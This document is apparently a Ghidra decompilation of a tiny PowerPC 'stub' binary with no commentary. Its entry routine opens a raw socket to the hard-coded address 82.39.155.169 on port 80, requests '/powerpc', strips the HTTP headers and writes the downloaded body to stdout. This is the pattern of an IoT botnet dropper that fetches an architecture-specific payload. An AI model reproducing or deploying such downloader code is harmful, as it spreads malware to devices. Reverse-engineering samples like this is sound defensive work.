/*
 * Decompilato con Ghidra 11.4.3
 * Programma: stub4b5c4977.bin
 * Architettura: PowerPC:BE:32:e500
 * Filtro funzioni: .*
 */

// ---- FUN_10000094 @ 10000094 ----

uint FUN_10000094(int param_1,int param_2,int param_3,uint param_4)

{
  return param_2 << 0x10 | param_4 | param_1 << 0x18 | param_3 << 8;
}


// ---- FUN_100000b0 @ 100000b0 ----

void FUN_100000b0(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined4 local_18;
  undefined4 local_14;
  undefined4 local_10;
  
  local_18 = param_1;
  local_14 = param_2;
  local_10 = param_3;
  FUN_100002a8(0x66,3,&local_18);
  return;
}


// ---- FUN_100000ec @ 100000ec ----

void FUN_100000ec(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  FUN_100002a8(4,param_1,param_2,param_3);
  return;
}


// ---- FUN_10000124 @ 10000124 ----

void FUN_10000124(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  FUN_100002a8(3,param_1,param_2,param_3);
  return;
}


// ---- FUN_1000015c @ 1000015c ----

void FUN_1000015c(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined4 local_18;
  undefined4 local_14;
  undefined4 local_10;
  
  local_18 = param_1;
  local_14 = param_2;
  local_10 = param_3;
  FUN_100002a8(0x66,1,&local_18);
  return;
}


// ---- FUN_10000198 @ 10000198 ----

undefined4 FUN_10000198(void)

{
  char cVar1;
  undefined4 uVar2;
  int iVar3;
  char *pcVar4;
  uint uVar5;
  byte local_138 [4];
  undefined2 local_134;
  undefined2 local_132;
  undefined4 local_130;
  undefined1 auStack_124 [292];
  
  pcVar4 = "powerpc";
  iVar3 = 0;
  while( true ) {
    cVar1 = *pcVar4;
    pcVar4 = pcVar4 + 1;
    if (cVar1 == '\0') break;
    iVar3 = iVar3 + 1;
  }
  local_134 = 2;
  local_132 = 0x50;
  local_130 = FUN_10000094(0x52,0x27,0x9b,0xa9);
  uVar2 = FUN_1000015c(2,1,0);
  FUN_100000b0(uVar2,&local_134,0x10);
  FUN_100000ec(uVar2,"GET /powerpc HTTP/1.0\r\n\r\n",iVar3 + 0x12);
  uVar5 = 0;
  do {
    iVar3 = FUN_10000124(uVar2,local_138,1);
    if (iVar3 != 1) break;
    uVar5 = uVar5 << 8 | (uint)local_138[0];
  } while (uVar5 != 0xd0a0d0a);
  while( true ) {
    iVar3 = FUN_10000124(uVar2,auStack_124,0x100);
    if (iVar3 == 0) break;
    FUN_100000ec(1,auStack_124);
  }
  return 1;
}


// ---- entry @ 100002a4 ----

undefined4 entry(void)

{
  char cVar1;
  undefined4 uVar2;
  int iVar3;
  char *pcVar4;
  uint uVar5;
  byte abStack_138 [4];
  undefined2 uStack_134;
  undefined2 uStack_132;
  undefined4 uStack_130;
  undefined1 auStack_124 [292];
  
  pcVar4 = "powerpc";
  iVar3 = 0;
  while( true ) {
    cVar1 = *pcVar4;
    pcVar4 = pcVar4 + 1;
    if (cVar1 == '\0') break;
    iVar3 = iVar3 + 1;
  }
  uStack_134 = 2;
  uStack_132 = 0x50;
  uStack_130 = FUN_10000094(0x52,0x27,0x9b,0xa9);
  uVar2 = FUN_1000015c(2,1,0);
  FUN_100000b0(uVar2,&uStack_134,0x10);
  FUN_100000ec(uVar2,"GET /powerpc HTTP/1.0\r\n\r\n",iVar3 + 0x12);
  uVar5 = 0;
  do {
    iVar3 = FUN_10000124(uVar2,abStack_138,1);
    if (iVar3 != 1) break;
    uVar5 = uVar5 << 8 | (uint)abStack_138[0];
  } while (uVar5 != 0xd0a0d0a);
  while( true ) {
    iVar3 = FUN_10000124(uVar2,auStack_124,0x100);
    if (iVar3 == 0) break;
    FUN_100000ec(1,auStack_124);
  }
  return 1;
}


// ---- FUN_100002a8 @ 100002a8 ----

undefined4
FUN_100002a8(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
            undefined4 param_5,undefined4 param_6)

{
  undefined4 *puVar1;
  byte in_cr0;
  
  syscall();
  if (!(bool)(in_cr0 & 1)) {
    return param_2;
  }
  puVar1 = (undefined4 *)FUN_10000300(param_2,param_3,param_4,param_5,param_6);
  *puVar1 = param_2;
  return 0xffffffff;
}


// ---- FUN_10000300 @ 10000300 ----

undefined * FUN_10000300(void)

{
  return &DAT_10010330;
}


